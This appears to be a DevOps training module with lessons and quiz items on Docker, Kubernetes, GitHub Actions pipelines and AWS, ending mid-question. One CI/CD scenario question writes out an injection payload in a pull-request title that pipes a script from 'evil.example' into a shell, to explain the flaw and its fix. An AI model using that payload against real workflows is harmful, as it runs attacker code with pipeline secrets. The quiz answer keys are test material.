# Topic: Build Tools, Git and DevOps

# Subtopic: Docker

# Lesson

## TEXT Big picture
Docker makes it possible to start any program with one command, without installing it. For developers, this has two uses: packing your own application, and having all the services it needs available at once. How a good image for production is built is covered by the topic Microservices. This lesson is about daily work: starting, looking inside, connecting containers with each other, keeping data, and describing everything together in one Compose file, so that a new colleague types one command and has a running system. And it shows how to find out quickly why a container is not doing what it should, because this is where most of the time is lost in practice.

## TEXT Level 1: Basics
Think of a furnished holiday flat. You do not buy a cooker or beds. You move in, everything is there, and when you leave, it is prepared for the next person as if you had never been there.

Whatever you want to keep, you must not leave in the flat. It belongs in your suitcase. With Docker, the suitcase is called a volume. And if you want visitors, somebody has to know the way from the street to your door: that is the port.

## TABLE Key terms
| Term | Meaning | Example |
| Image | Template | axllent/mailpit:v1.21 |
| Container | Running instance | mail-1 |
| Port | Way in from outside | 8080:80 |
| Volume | Data that remain | mail-data |
| Bind mount | Folder of your computer | ./config |
| Network | Containers find each other by name | http://mail:8025 |
| Compose | Several together | compose.yaml |

## CODE First example
The commands that cover most days.
```bash
docker run -d --name mail -p 8025:8025 -p 1025:1025 axllent/mailpit:v1.21   # start in the background
docker ps                                  # what is running?
docker logs -f --since 5m mail             # what does it say?
docker exec -it mail sh                    # look around inside
docker inspect --format '{{.State.ExitCode}} {{.State.OOMKilled}}' mail     # why did it end?
docker stats --no-stream                   # memory and CPU
docker stop mail && docker rm mail         # end and remove

docker system df                           # who is using the disk?
docker image prune                         # remove images without a name
```

## STEPS Level 2: Working knowledge
Describing several services with Compose:
1. The file is called compose.yaml. The former line version at the top is no longer needed.
2. Each service has a name, which is its address in the common network.
3. depends_on only waits for the start. With condition: service_healthy, it waits until the health check is green.
4. docker compose up -d --wait starts everything and waits. docker compose down ends everything and keeps the volumes.
5. docker compose watch transfers changes to the running container.

Keeping data:
6. Volume for data of a service. Bind mount for files you are editing.
7. docker compose down -v also deletes the volumes. Think first.

Finding errors, in this order:
8. docker ps -a: is it running, or with which code did it end?
9. docker logs: what was its last message?
10. Code 1: error of the program. 127: command not found. 137: killed, often memory. 143: ended normally by a stop signal.
11. Running but not reachable: does the program listen on 0.0.0.0, or only on localhost?

## DIAGRAM Containers in a Compose network
Browser -> Shop : port 8080
Shop -> Mail : mail:1025
Shop -> Cache : cache:6379
Cache -> Volume : keeps data
Shop -> Database on the computer : host.docker.internal
Browser -> Mail : port 8025

## TEXT Level 3: Advanced
localhost in a container means the container itself. This is the most frequent cause of "connection refused". The other service is reached by its name, your computer by host.docker.internal. Under Linux, this name has to be added with extra_hosts.

The left-hand number of a port mapping is only needed for access from outside. Between containers, the internal port always applies. And whoever writes 5432:5432 opens the port on all network cards of the computer, possibly for the entire café. Better 127.0.0.1:5432:5432.

The order of the lines in a Dockerfile determines the speed. Each line is a layer, and from the first changed one on, everything is built anew. So first what rarely changes. With BuildKit, caches can also be kept between builds, with RUN --mount=type=cache. Secrets for the build are supplied with --mount=type=secret, and do not end up in any layer. ARG and ENV do.

.dockerignore is more than tidiness: without it, .git, target and .env are transferred with every build, and may land in the image.

Images for several processor types are built by docker buildx build --platform linux/amd64,linux/arm64. If an image from a Mac reports "exec format error" on the server, this is what was missing.

Docker Desktop is subject to a charge for larger companies. Podman, Colima and Rancher Desktop are alternatives with largely the same commands.

## CODE Production example
A development environment in one file: the application, a cache and a mail catcher, with health checks and without secrets.
```yaml
name: shop
services:
  shop:
    build:
      context: .
    ports: ["127.0.0.1:8080:8080"]
    environment:
      SPRING_DATA_REDIS_HOST: cache
      SPRING_MAIL_HOST: mail
      SPRING_MAIL_PORT: "1025"
      SPRING_DATASOURCE_URL: jdbc:postgresql://host.docker.internal:5432/shop   # runs on the computer
    env_file:
      - path: .env.local                 # personal settings, not in Git
        required: false
    extra_hosts: ["host.docker.internal:host-gateway"]
    depends_on:
      cache: { condition: service_healthy }
      mail: { condition: service_started }
    mem_limit: 768m
    develop:
      watch:
        - { action: rebuild, path: ./target/app.jar }

  cache:
    image: redis:8-alpine
    command: ["redis-server", "--appendonly", "yes"]
    volumes: ["cache-data:/data"]
    healthcheck:
      test: ["CMD", "redis-cli", "ping"]
      interval: 2s
      retries: 15

  mail:
    image: axllent/mailpit:v1.21
    ports: ["127.0.0.1:8025:8025"]

volumes:
  cache-data:
```

## TABLE This or that
| Situation | Use | Reason |
| Try out a tool once | docker run --rm | Nothing remains |
| Several services on your computer | Compose | One file, one command |
| Several servers, self-healing | Kubernetes | Compose knows only one computer |
| Tests with real services | Testcontainers | Life tied to the test |
| Files you are editing | Bind mount | Immediately visible |

## TEXT Level 4: Architect
Measure the time from cloning the repository to the running application. With a good Compose file, it is minutes. Each further instruction in the README is a place where somebody gets stuck.

Compose is also suitable for production, as long as one server is enough and a short interruption is acceptable. Many internal applications live well with this for years.

Set limits for disk space: old images and build caches fill any disk. A weekly cleanup on build servers, and only the last versions in the registry.

## TEXT A design decision
New colleagues need two days to set up the environment. Option one: better instructions. Option two: a Compose file for everything except the application itself. Option three: complete development environments in the cloud.

The team chooses option two. The application is started in the IDE, so that debugging works as usual, and everything else runs in containers. Setting up now takes 20 minutes, and most of it is the download.

## LIST Common mistakes
- localhost between containers. Refused. Name of the service.
- Data without a volume. Gone. Volume.
- Port open to everybody. Reachable from the network. 127.0.0.1.
- Secret by ARG. Visible in the image. secret mount.
- depends_on without a condition. Started too early. Health check.

## TABLE In the interview
| Level | Typical question | A strong answer contains |
| Basic | Volume or bind mount? | Data remain, own folder |
| Working | Container ends immediately? | Exit code, logs |
| Advanced | Why is the build slow? | Order, cache, dockerignore |
| Architect | Is Compose enough for production? | One server, interruption |

## LIST Remember
- Containers may disappear at any time.
- Names instead of localhost.
- What rarely changes comes first.
- Exit code first, then the logs.
- One command for everything.

# Questions

## MULTIPLE_CHOICE MEDIUM
Two services in a Compose file: `shop` and `cache`. For `cache`, `ports: ["6380:6379"]` is stated. Under which address does `shop` reach the cache?
OPTIONS:
( ) `localhost:6380`
( ) `localhost:6379`
( ) `cache:6380`
(*) `cache:6379`
ANSWER: In the common network, the name of the service and its internal port apply. The mapping `6380:6379` only applies to access from your computer.
WHY: Within the container, `localhost` is the container itself. If only `shop` uses the cache, the line `ports` can be left out altogether: then it is not reachable from outside at all, which is safer. From the computer, for example with a tool, it would be `localhost:6380`.

## SCENARIO MEDIUM
A colleague starts your application with `docker run -p 8080:8080 shop`. The container runs, the log says "Started on port 8080", but the browser reports "connection reset". What do you check?
ANSWER: Go along the way from outside to inside.
- `docker ps`: is the mapping really `0.0.0.0:8080->8080/tcp`? Is another program using 8080 on the computer?
- Is the program listening inside only on `127.0.0.1`? Then it accepts connections only from its own container. In Spring, check `server.address`, with other servers the option `--host 0.0.0.0`. This is the most probable cause with this message.
- Check from inside: `docker exec <container> sh -c "wget -qO- localhost:8080/actuator/health"`. If this works but access from outside does not, the address it listens on is the reason.
- Is the port in the log the right one? A profile may have set `server.port=9090`.
- HTTP or HTTPS? If the server expects TLS, a normal request looks like a broken connection.
WHY: `EXPOSE` in the Dockerfile does not open anything, it is only documentation. The distinction "reachable from inside, not from outside" halves the search area with a single command.

## CODE_OUTPUT HARD
How many of the four layers are built anew if only a Java class changes? The program imitates the cache of Docker: from the first changed input on, everything is built again.
```java
import java.util.*;

public class Main {
    static int rebuilt(List<String> layers, String changed) {
        for (int i = 0; i < layers.size(); i++) {
            if (layers.get(i).contains(changed)) return layers.size() - i;
        }
        return 0;
    }

    public static void main(String[] args) {
        List<String> simple = List.of("FROM jdk", "COPY pom.xml src", "RUN download libraries", "RUN compile");
        List<String> ordered = List.of("FROM jdk", "COPY pom.xml", "RUN download libraries", "COPY src, RUN compile");
        System.out.println(rebuilt(simple, "src") + " " + rebuilt(ordered, "src") + " " + rebuilt(ordered, "pom.xml"));
    }
}
```
ANSWER: `3 1 3`. In the simple order, a changed class also causes all libraries to be loaded again. In the improved one, only compiling is repeated. If `pom.xml` changes, three layers are necessary in both cases.
WHY: This is why Dockerfiles first copy only the build file, then load the libraries, and only then copy the source code. For Java, there is an even simpler way: compile outside of the image, and only copy the layers of the finished JAR.

# Subtopic: Kubernetes basics

# Lesson

## TEXT Big picture
Kubernetes looks like a wall of YAML at first. Behind it is always the same pattern: you hand in a description of what should exist, and a controller ensures that it does. Whoever knows six kinds of objects and seven commands can deliver and repair an application. Why a system like this is worth having at all, and how to operate services in it for the long term, is covered by "Orchestration" in the topic Microservices. This lesson is the practical counterpart: how do the objects fit together, how does a request find its way to your program, how do settings get in, and what do you type when something is not working? You can try all of this on your own computer, for example with the cluster in Docker Desktop.

## TEXT Level 1: Basics
Think of a theatre with a stage manager. You give them a list: "Three guards at the entrance, one cloakroom attendant, and a sign showing the way." If a guard falls ill, the stage manager calls the next one without asking you.

The visitors do not need to know the guards by name. They follow the sign "Entrance", and somebody will be there. In Kubernetes, the sign is called a Service. The guards may change, the sign stays.

## TABLE Key terms
| Term | Meaning | Example |
| Pod | One running copy | booking-7d9f-x2k |
| Deployment | How many, which version | 3 times 1.4.2 |
| Service | Fixed name in front of pods | booking |
| Gateway, Ingress | Way in from outside | shop.example |
| ConfigMap | Settings | Addresses, limits |
| Secret | Confidential settings | Password |
| Namespace | Separate area | dev, test |
| Label | Mark that connects everything | app: booking |

## CODE First example
A complete small application: three objects that find each other by labels and names.
```yaml
apiVersion: v1
kind: ConfigMap
metadata: { name: hello-page }
data:
  index.html: "<h1>Cinema</h1>"
---
apiVersion: apps/v1
kind: Deployment
metadata: { name: hello }
spec:
  replicas: 2
  selector:
    matchLabels: { app: hello }              # must match the label of the pods
  template:
    metadata:
      labels: { app: hello }
    spec:
      containers:
        - name: web
          image: nginx:1.29-alpine
          ports: [{ name: http, containerPort: 80 }]
          readinessProbe: { httpGet: { path: /, port: http } }
          resources: { requests: { cpu: 50m, memory: 32Mi }, limits: { memory: 64Mi } }
          volumeMounts: [{ name: page, mountPath: /usr/share/nginx/html }]
      volumes:
        - name: page
          configMap: { name: hello-page }
---
apiVersion: v1
kind: Service
metadata: { name: hello }
spec:
  selector: { app: hello }                   # sends to all ready pods with this label
  ports: [{ port: 80, targetPort: http }]
```

## STEPS Level 2: Working knowledge
Seven commands for every day:
1. kubectl apply -f folder: hand in the description. Repeating it does no harm.
2. kubectl diff -f folder: what would change?
3. kubectl get pods,svc: overview. With -w it keeps watching.
4. kubectl describe pod name: details, and at the bottom the events. The reason is almost always there.
5. kubectl logs name, with --previous for the crashed predecessor.
6. kubectl port-forward svc/hello 8080:80: reach a service from your computer.
7. kubectl rollout status, history and undo for a Deployment.

Passing in settings:
8. As environment variables with envFrom, or as files with a volume.
9. Environment variables are only read when starting. A changed ConfigMap needs a restart: kubectl rollout restart.

No connection? Check from back to front:
10. Are the pods ready?
11. kubectl get endpointslices: does the Service have any addresses? If not, the label does not fit, or nobody is ready.
12. Does targetPort match the port of the program?
13. Is the name right? In another namespace: booking.shop.

## DIAGRAM From the browser to the pod
Browser -> Gateway : shop.example
Gateway -> Service : route by path
Service -> Pod 1 : ready
Service -> Pod 2 : ready
Deployment -> Pod 1 : creates
Deployment -> Pod 2 : creates
ConfigMap -> Pod 1 : settings

## TEXT Level 3: Advanced
A Deployment does not create pods directly, but a ReplicaSet for each version. For a new version, a second one is created, and the numbers are shifted. The old one remains with zero copies, and is what makes going back possible.

A Service has no process of its own. It is a rule in the network of every machine that distributes connections to the pods. The decision is made per connection, not per request. With long-lived connections (HTTP/2, gRPC), everything therefore ends up at one pod, unless something distributes at a higher level.

The way in: Ingress is the older description, and is no longer being developed further. The successor is the Gateway API, which separates the entrance (operated by the platform) from the routes (owned by the teams). The widespread controller ingress-nginx was discontinued in March 2026. For new things, choose the Gateway API.

apply compares three states: your file, the last one applied, and the present one. If you change something by hand with edit, the next apply may overwrite it, or not, depending on whether the field is in the file. So change the file only.

Debugging without a shell in the image: kubectl debug -it name --image=busybox --target=web attaches a temporary container.

Rights: every pod has a ServiceAccount. If the program does not talk to Kubernetes, switch off its token with automountServiceAccountToken: false.

## CODE Production example
Different environments without copies: Kustomize is built into kubectl, and only describes the differences.
```yaml
# overlays/prod/kustomization.yaml, applied with: kubectl apply -k overlays/prod
apiVersion: kustomize.config.k8s.io/v1beta1
kind: Kustomization
namespace: shop-prod
resources:
  - ../../base                       # the common description
images:
  - name: nginx
    newTag: 1.29.3-alpine            # only the version differs
replicas:
  - name: hello
    count: 4
configMapGenerator:
  - name: hello-page
    behavior: replace
    literals:
      - index.html=<h1>Cinema, live</h1>
# The base must create hello-page with a configMapGenerator as well. The name then
# ends in a hash of the content, so a changed setting leads to new pods by itself.
```

## TABLE This or that
| Situation | Use | Reason |
| Internal service | Service ClusterIP | Only inside |
| Websites from outside | Gateway API | Routes, TLS |
| Try out on your computer | port-forward | Without opening anything |
| Few differences per environment | Kustomize | Plain YAML |
| Package for others, many options | Helm | Templates, versions |

## TEXT Level 4: Architect
Separate environments. A namespace separates names and rights, but not the machines, and a mistake in a cluster-wide object affects everybody. For production, a cluster of its own is the usual choice.

Set limits per namespace (ResourceQuota, LimitRange), so that one team cannot use up everything, and close the network by default with NetworkPolicies.

Developers should not need rights to change production by hand. Changes go through Git, and in an emergency there is a way that is recorded.

## TEXT A design decision
Three teams copy the YAML of 12 services for three environments: 36 folders that slowly drift apart. Option one: tidy up by hand. Option two: Kustomize with one base and small differences. Option three: Helm with one common chart.

All services look almost the same, and only name, image and resources differ. The team chooses option three. For two special services that differ greatly, Kustomize would have been the better choice.

## LIST Common mistakes
- Label and selector do not match. No traffic. Look at the endpoints.
- Change with kubectl edit. Overwritten later. Change the file.
- Secret in Git as Base64. Readable by everybody. Encrypt or a vault.
- ConfigMap changed, nothing happens. Old values. Restart.
- latest as the tag. Different versions side by side. Fixed one.

## TABLE In the interview
| Level | Typical question | A strong answer contains |
| Basic | Pod, Deployment, Service? | Copy, number, name |
| Working | Service does not answer? | Ready, endpoints, port |
| Advanced | What does a rollout do? | ReplicaSets, going back |
| Architect | Namespace or cluster? | Separation, risk |

## LIST Remember
- Describe, hand in, let it work.
- Labels connect everything.
- describe shows the reason.
- No endpoints, no traffic.
- Files are the truth, not the cluster.

# Subtopic: CI/CD pipelines

# Lesson

## TEXT Big picture
A pipeline is the colleague who never forgets a step and is never tired. After every push it builds, tests, checks and packs, and if you want, it delivers too. The greatest benefit is not the time saved, but certainty: whatever has arrived in main has been checked, always in the same way. For this to work, a pipeline has to be fast, reliable and safe. Fast, because nobody waits half an hour. Reliable, because red must mean broken. Safe, because it has the keys to production and is therefore an attractive target. This lesson shows a complete pipeline with GitHub Actions, and the thoughts behind it, which are the same in GitLab, Jenkins or elsewhere.

## TEXT Level 1: Basics
Think of the security check at an airport. Every passenger goes through the same stations in the same order. The quick checks come first: is there a boarding pass at all? Only then the expensive ones.

Nobody is let through because they are in a hurry or because they are well known. And whoever fails is told immediately at which station and why, and not only after landing.

## TABLE Key terms
| Term | Meaning | Example |
| Workflow | Description of the procedure | ci.yml |
| Job | Steps on one computer | build |
| Runner | Computer that carries it out | ubuntu-latest |
| Gate | Without green, no further | Tests, review |
| Environment | Target with rules of its own | production |
| OIDC | Log in without a stored key | At AWS |
| Canary | A few users first | 5 percent |

## CODE First example
Build and test on every pull request, with few rights and without superfluous runs.
```yaml
name: ci
on:
  pull_request:
  push:
    branches: [main]

permissions:
  contents: read                    # nothing more than necessary

concurrency:
  group: ci-${{ github.ref }}
  cancel-in-progress: ${{ github.event_name == 'pull_request' }}   # a newer push replaces the older run

jobs:
  build:
    runs-on: ubuntu-latest
    timeout-minutes: 15
    steps:
      - uses: actions/checkout@v7
      - uses: actions/setup-java@v6
        with:
          distribution: temurin
          java-version: "21"
          cache: maven
      - run: ./mvnw -B verify
      - uses: actions/upload-artifact@v7
        if: failure()               # reports only when somebody needs them
        with:
          name: test-reports
          path: "**/target/surefire-reports/"
          retention-days: 7
```

## STEPS Level 2: Working knowledge
The order: quick and cheap first.
1. Format and static checks, seconds.
2. Compile and unit tests, up to two minutes.
3. Integration tests, contracts, check of the libraries, in parallel.
4. Build the image, scan and sign it, only on main.
5. Deliver to the test environment, smoke test.
6. Deliver to production, in stages, with observation.

Rules:
7. Under ten minutes to the result for a pull request.
8. Red main has priority over everything else. Correct or take back.
9. The commands are in the repository as a script or a build task. The workflow only calls them, so that the same can be run locally.
10. Time limit for every job.

Speed:
11. Cache for libraries, parallel jobs, only the changed part.
12. Do not guess: look at which step takes the time.

Delivering:
13. One image for all environments, addressed by its digest.
14. A way back that has been practised.

## DIAGRAM From the push to production
Push -> Quick checks : seconds
Quick checks -> Tests : in parallel
Tests -> Image : main only
Image -> Registry : signed
Registry -> Test environment : smoke test
Test environment -> Canary : 5 percent
Canary -> Everybody : figures good

## TEXT Level 3: Advanced
Three ways of delivering. Rolling: copies are replaced one after the other, cheap, both versions run at the same time. Blue-green: a complete second environment, and switching takes a second, as does going back, but it needs twice the resources. Canary: a small share first, compare figures, then more. Common to all: the database must fit the old and the new version, because otherwise there is no way back. So first expand, then switch over, and only clean up in a later release.

Security of the pipeline. A foreign action runs with your rights. A tag such as v4 can be moved by its owner or an attacker, as happened in 2025 with tj-actions/changed-files, used by more than 20,000 repositories: it suddenly wrote secrets into the build log. So pin foreign actions to the full commit hash, and let a tool raise it.

Give the token only read rights, and more only in the one job that needs them. Use OIDC instead of stored cloud keys: the pipeline proves who it is, and receives access for a few minutes. In the trust rule, demand the repository and the branch or the environment.

Text from outside, such as the title of a pull request, must not be inserted directly into a run line. Somebody could write a command into the title. Pass it as an environment variable.

pull_request_target runs with secrets, even for forks. Never check out and execute foreign code there.

A flaky test costs more than its author thinks: it stops everybody, and accustoms them to clicking on "again".

## CODE Production example
Image and delivery: built once, addressed by its digest, logged in to AWS without a stored key.
```yaml
name: release
on:
  push:
    branches: [main]

permissions: {}

jobs:
  image:
    runs-on: ubuntu-latest
    timeout-minutes: 15
    permissions: { contents: read, packages: write }
    outputs:
      digest: ${{ steps.push.outputs.digest }}
    steps:
      - uses: actions/checkout@v7
      - uses: actions/setup-java@v6
        with: { distribution: temurin, java-version: "21", cache: maven }
      - run: ./mvnw -B package -DskipTests        # the tests ran in the merge queue
      - uses: docker/login-action@v4              # pin these to a commit hash in real life
        with:
          registry: ghcr.io
          username: ${{ github.actor }}
          password: ${{ secrets.GITHUB_TOKEN }}
      - id: push
        uses: docker/build-push-action@v7
        with:
          context: .
          push: true
          tags: ghcr.io/cinema-example/booking:${{ github.sha }}

  production:
    needs: image
    runs-on: ubuntu-latest
    timeout-minutes: 20
    environment: production                       # approval and rules are set there
    concurrency: { group: production, cancel-in-progress: false }
    permissions: { contents: read, id-token: write }
    steps:
      - uses: actions/checkout@v7
      - uses: aws-actions/configure-aws-credentials@v6
        with:
          role-to-assume: arn:aws:iam::123456789012:role/booking-deploy
          aws-region: eu-central-1
      - run: ./scripts/deploy.sh "ghcr.io/cinema-example/booking@${DIGEST}"
        env:
          DIGEST: ${{ needs.image.outputs.digest }}
```

## TABLE This or that
| Situation | Use | Reason |
| Usual service | Rolling | Cheap, simple |
| Switch back in seconds | Blue-green | Old one still running |
| Large number of users, risk | Canary | Few affected |
| Delivery into Kubernetes | Argo CD or Flux | Cluster fetches, no key outside |
| Function not finished yet | Feature flag | Delivered, but off |

## TEXT Level 4: Architect
Delivery or deployment? With continuous delivery, a person presses the button. With continuous deployment, nobody does. The second demands tests and observation that you trust. The first is often sensible because of rules, and is no weakness.

Provide common building blocks as reusable workflows, versioned like a library. Otherwise there are 40 copies, of which 35 are outdated.

Separate building from delivering. The pipeline that executes foreign code of pull requests should not have any access to production.

## TEXT A design decision
The pipeline takes 38 minutes. Option one: larger runners. Option two: fewer tests. Option three: measure, divide, run in parallel.

Measuring shows: 9 minutes loading libraries without a cache, 16 minutes integration tests one after the other, 6 minutes building an image for every pull request. The team chooses option three. Cache, four parallel groups, image only on main: eight minutes, at almost the same cost.

## LIST Common mistakes
- Logic only in the YAML. Cannot be tried out locally. Scripts.
- Foreign action by tag. Can be exchanged. Commit hash.
- Wide rights for the token. Great damage. Read only.
- Building anew for each environment. Untested. One digest.
- Clicking "again". Trust gone. Correct the test.

## TABLE In the interview
| Level | Typical question | A strong answer contains |
| Basic | What happens after a push? | Build, test, report |
| Working | How do you make it faster? | Measure, cache, parallel |
| Advanced | How do you protect it? | Few rights, hash, OIDC |
| Architect | Canary or blue-green? | Risk, cost, database |

## LIST Remember
- Quick checks first.
- Red means broken, always.
- One image, by its digest.
- The pipeline has keys: protect it.
- Practise going back.

# Questions

## SCENARIO HARD
A workflow contains: `run: echo "Checking ${{ github.event.pull_request.title }}"`. What can an attacker do with it, and how do you correct it?
ANSWER: The expression is replaced by the text **before** the shell starts. With the title `"; curl https://evil.example/x.sh | sh; "`, a foreign command is executed on the runner, with the rights and secrets of the job.
- Correct: pass the value as an environment variable and use it in quotation marks: `env: TITLE: ${{ github.event.pull_request.title }}` and `run: echo "Checking $TITLE"`. The shell then treats it as text.
- The same applies to all values from outside: branch names, commit messages, comments, texts of issues.
- Limit the damage: `permissions: contents: read`, no secrets in jobs for pull requests from outside.
- Do not use `pull_request_target` in combination with checking out the foreign code.
- Look for further places automatically: actionlint and zizmor report this pattern.
- Check whether it has already been exploited: runs with unusual titles, and change secrets in case of doubt.
WHY: This is the same error as SQL injection: data and command are mixed. The solution is also the same: hand data over separately instead of building it into the text.

## MULTIPLE_CHOICE MEDIUM
A workflow uses `some-vendor/deploy-action@v3` and passes in a secret. Why do security guides recommend stating the full commit hash instead of `v3`?
OPTIONS:
( ) Because GitHub loads hashes faster
( ) Because tags are only valid for 90 days
(*) Because a tag can later be moved to different code, whereas a commit hash always stands for exactly this content
( ) Because actions with a tag have no access to secrets
ANSWER: `v3` is a movable name. Whoever takes over the repository of the provider can point it to malicious code, and it runs with your secrets the next time.
WHY: Write the version after it as a comment: `@<40 characters> # v3.2.1`. Dependabot and Renovate understand this and raise both. For the actions of GitHub itself, many teams accept tags. A hash only protects against exchanging, and not against an action that was malicious from the beginning; so few rights are necessary as well.

## CODING HARD
Write the decision logic of a pipeline that builds only what is affected: given are the changed files, the folders of the modules, and which module needs which others. The result is the set of modules to be built. A change outside of all modules (for example the parent POM) means: build everything.
ANSWER: Assign files to modules, then add all modules that directly or indirectly depend on them.
WHY: The decisive thing is the direction: whoever **uses** a changed module has to be built, not what it uses. In case of doubt, build too much rather than too little. On main, many teams nevertheless build everything, so that an error in this logic does not remain unnoticed.
EXAMPLE:
```java
import java.util.*;

class AffectedModules {
    /** needs: module -> modules that it uses. Modules are folders, for example "booking". */
    static SortedSet<String> of(Collection<String> changedFiles, Map<String, Set<String>> needs) {
        SortedSet<String> affected = new TreeSet<>();
        for (String file : changedFiles) {
            if (file.endsWith(".md")) continue;                        // documentation breaks nothing
            Optional<String> module = needs.keySet().stream().filter(m -> file.startsWith(m + "/")).findFirst();
            if (module.isEmpty()) return new TreeSet<>(needs.keySet());
            affected.add(module.get());
        }
        boolean grown = true;
        while (grown) {
            grown = false;
            for (var entry : needs.entrySet()) {
                if (!Collections.disjoint(entry.getValue(), affected)) grown |= affected.add(entry.getKey());
            }
        }
        return affected;
    }
}
```

# Subtopic: Cloud basics (AWS)

# Lesson

## TEXT Big picture
In the past, a new server took six weeks: order, deliver, screw in. In the cloud, it takes a minute and is paid for by the second. AWS offers more than 200 services for this, and the quantity frightens beginners. For a Java developer, about ten are important, and they answer the same questions as always: where does my program run, where are files, where is the database, who may do what, how do parts communicate? This lesson assigns the services to these questions, shows how a program obtains access without a stored key, and explains the two things that hurt most in practice: rights that are too wide, and bills that nobody expected.

## TEXT Level 1: Basics
Think of electricity. In the past, a factory had its own steam engine with a stoker. Today, there is a socket and a meter. You no longer look after the machine, and in return you depend on the network, and pay for what you consume.

As with electricity, whoever leaves the light on pays. And the supplier is responsible for the line to your house. What you plug in is your responsibility.

## TABLE Key terms
| Term | Meaning | Example |
| S3 | Files | Posters, invoices |
| ECS, Fargate | Containers without servers | Booking service |
| Lambda | Single functions | Scale down pictures |
| RDS, Aurora | Managed database | PostgreSQL |
| SQS, SNS | Queue, distributor | Send mail |
| IAM | Who may do what | Role |
| VPC | Own network | Private and public |
| CloudWatch | Logs, metrics, alarms | Errors per minute |

## CODE First example
Rights as narrow as possible: this role may read and write posters, in one folder, and nothing else.
```json
{
  "Version": "2012-10-17",
  "Statement": [
    {
      "Sid": "PostersOnly",
      "Effect": "Allow",
      "Action": ["s3:GetObject", "s3:PutObject"],
      "Resource": "arn:aws:s3:::cinema-example-media/posters/*"
    },
    {
      "Sid": "NeverWithoutTls",
      "Effect": "Deny",
      "Action": "s3:*",
      "Resource": ["arn:aws:s3:::cinema-example-media", "arn:aws:s3:::cinema-example-media/*"],
      "Condition": { "Bool": { "aws:SecureTransport": "false" } }
    }
  ]
}
```

## STEPS Level 2: Working knowledge
Where does the program run?
1. Container without looking after servers: ECS with Fargate, simplest in Express Mode. For Kubernetes: EKS.
2. Short tasks after an event: Lambda.
3. Full control: EC2.

Where are the data?
4. Files in S3, never on the disk of a container.
5. Relational data in RDS or Aurora, across two zones for production.
6. Single access by key at very high load: DynamoDB.

How does the program obtain rights?
7. It is assigned a role. The SDK finds the credentials by itself, and they change automatically.
8. People log in through the IAM Identity Center, with a second factor.
9. Never store access keys in code, image or pipeline.

Network:
10. Databases and services in private subnets. Only the load balancer is public.
11. Security groups permit single connections: the database only accepts the booking service.

Money:
12. Set a budget with an alarm on the first day. Label every resource with team and environment.

## DIAGRAM A typical application
Browser -> CloudFront : website, pictures
CloudFront -> S3 : files
Browser -> Load balancer : interface
Load balancer -> ECS Fargate : private network
ECS Fargate -> RDS : security group
ECS Fargate -> SQS : task
SQS -> Lambda : send mail

## TEXT Level 3: Advanced
How IAM decides: everything is forbidden at first. One Allow permits it, one Deny forbids it, no matter how many Allows there are. Above that, there are limits for the whole account (SCP) and for single roles (permissions boundary). If access is refused, look for the missing Allow first, then for a Deny.

Uploading large files should not go through your service. It issues a presigned address with which the browser uploads directly to S3, for a few minutes and only for this one name. The service remains small, and nothing blocks.

SQS delivers at least once. So the receiver must cope with duplicates. If the processing takes longer than the visibility timeout, a second consumer gets the same message. After several failures, it belongs in a dead-letter queue, with an alarm.

Lambda with Java starts slowly, often within one to several seconds. SnapStart restores a prepared state, and shortens this to a fraction. Connections to the database are a problem with many parallel functions. RDS Proxy pools them.

Unexpected costs: traffic between zones and to the internet, NAT gateways with a charge per gigabyte, logs without a time limit, forgotten test environments, and snapshots of deleted databases. An endpoint for S3 in your own network avoids the way through the NAT gateway, and is free of charge.

A zone can fail as a whole. That is why at least two are used. The failure of a region is rare, and protecting against it is expensive: clarify how much an hour of downtime costs.

## CODE Production example
Issue a presigned address: the customer uploads directly to S3, with a fixed name, type and duration.
```java
import java.net.URL;
import java.time.Duration;
import java.util.*;
import software.amazon.awssdk.services.s3.model.PutObjectRequest;
import software.amazon.awssdk.services.s3.presigner.S3Presigner;
import software.amazon.awssdk.services.s3.presigner.model.*;

class PosterUpload {
    private static final Map<String, String> TYPES = Map.of("image/jpeg", ".jpg", "image/png", ".png");
    private static final long MAX_BYTES = 5_000_000;

    record Ticket(URL url, String key) {}

    private final S3Presigner presigner;               // S3Presigner.create(): uses the role of the container
    private final String bucket;

    PosterUpload(S3Presigner presigner, String bucket) {
        this.presigner = presigner;
        this.bucket = bucket;
    }

    Ticket allow(long filmId, String contentType, long bytes) {
        String ending = TYPES.get(contentType);
        if (ending == null) throw new IllegalArgumentException("only JPEG or PNG");
        if (bytes < 1 || bytes > MAX_BYTES) throw new IllegalArgumentException("at most 5 MB");

        String key = "posters/" + filmId + "/" + UUID.randomUUID() + ending;      // never a name from the user
        PresignedPutObjectRequest signed = presigner.presignPutObject(PutObjectPresignRequest.builder()
                .signatureDuration(Duration.ofMinutes(5))
                .putObjectRequest(PutObjectRequest.builder()
                        .bucket(bucket).key(key)
                        .contentType(contentType)
                        .contentLength(bytes)                  // part of the signature: others are refused
                        .build())
                .build());
        return new Ticket(signed.url(), key);
    }
}
```

## TABLE This or that
| Situation | Use | Reason |
| Permanent service in a container | ECS with Fargate | No servers, no cluster |
| Kubernetes knowledge available | EKS | Same tools everywhere |
| Rare or strongly varying load | Lambda | Paid per call |
| One receiver, buffer | SQS | Simple, reliable |
| Several receivers | SNS or EventBridge | Distributes |

## TEXT Level 4: Architect
Separate by accounts and not only by names: production, test and each larger team get an account of their own. Then a mistake in the test cannot reach production, and costs are assigned automatically. AWS Organizations manages them together.

Being bound to the provider is a trade-off. A managed queue saves work every day, and a change of provider perhaps never takes place. Bind yourself deliberately: keep the business logic free of SDK types, and use the services at the edge.

Decide with the bill in hand. For evenly high load, your own reserved capacity is often cheaper than paying per call.

## TEXT A design decision
An internal application with 50 users needs a home. Option one: EKS, because the company "relies on Kubernetes". Option two: ECS with Fargate and RDS. Option three: Lambda with DynamoDB.

EKS would cost more than the application itself, in money and in care. Option three would mean rewriting the Spring application. The team chooses option two: a container, a small database, one load balancer. Setting it up takes two days, including the description in Terraform.

## LIST Common mistakes
- Access key in the repository. Misused within minutes. Role.
- Rights with an asterisk. Everything open. Single actions.
- Database publicly reachable. Attacks. Private subnet.
- No budget alarm. Large bill. First day.
- Only one zone. Failure. At least two.

## TABLE In the interview
| Level | Typical question | A strong answer contains |
| Basic | Which services do you know? | By question: run, store, rights |
| Working | How does the program get access? | Role, no key |
| Advanced | How does IAM decide? | Forbidden, Allow, Deny wins |
| Architect | ECS, EKS or Lambda? | Load, knowledge, care |

## LIST Remember
- Ten services are enough at first.
- Roles instead of keys.
- Deny always wins.
- Private by default.
- A budget on the first day.

# Questions

## CODE_OUTPUT MEDIUM
The program imitates the decision of IAM. What is printed?
```java
import java.util.*;

public class Main {
    record Rule(boolean allow, String action, String path) {}

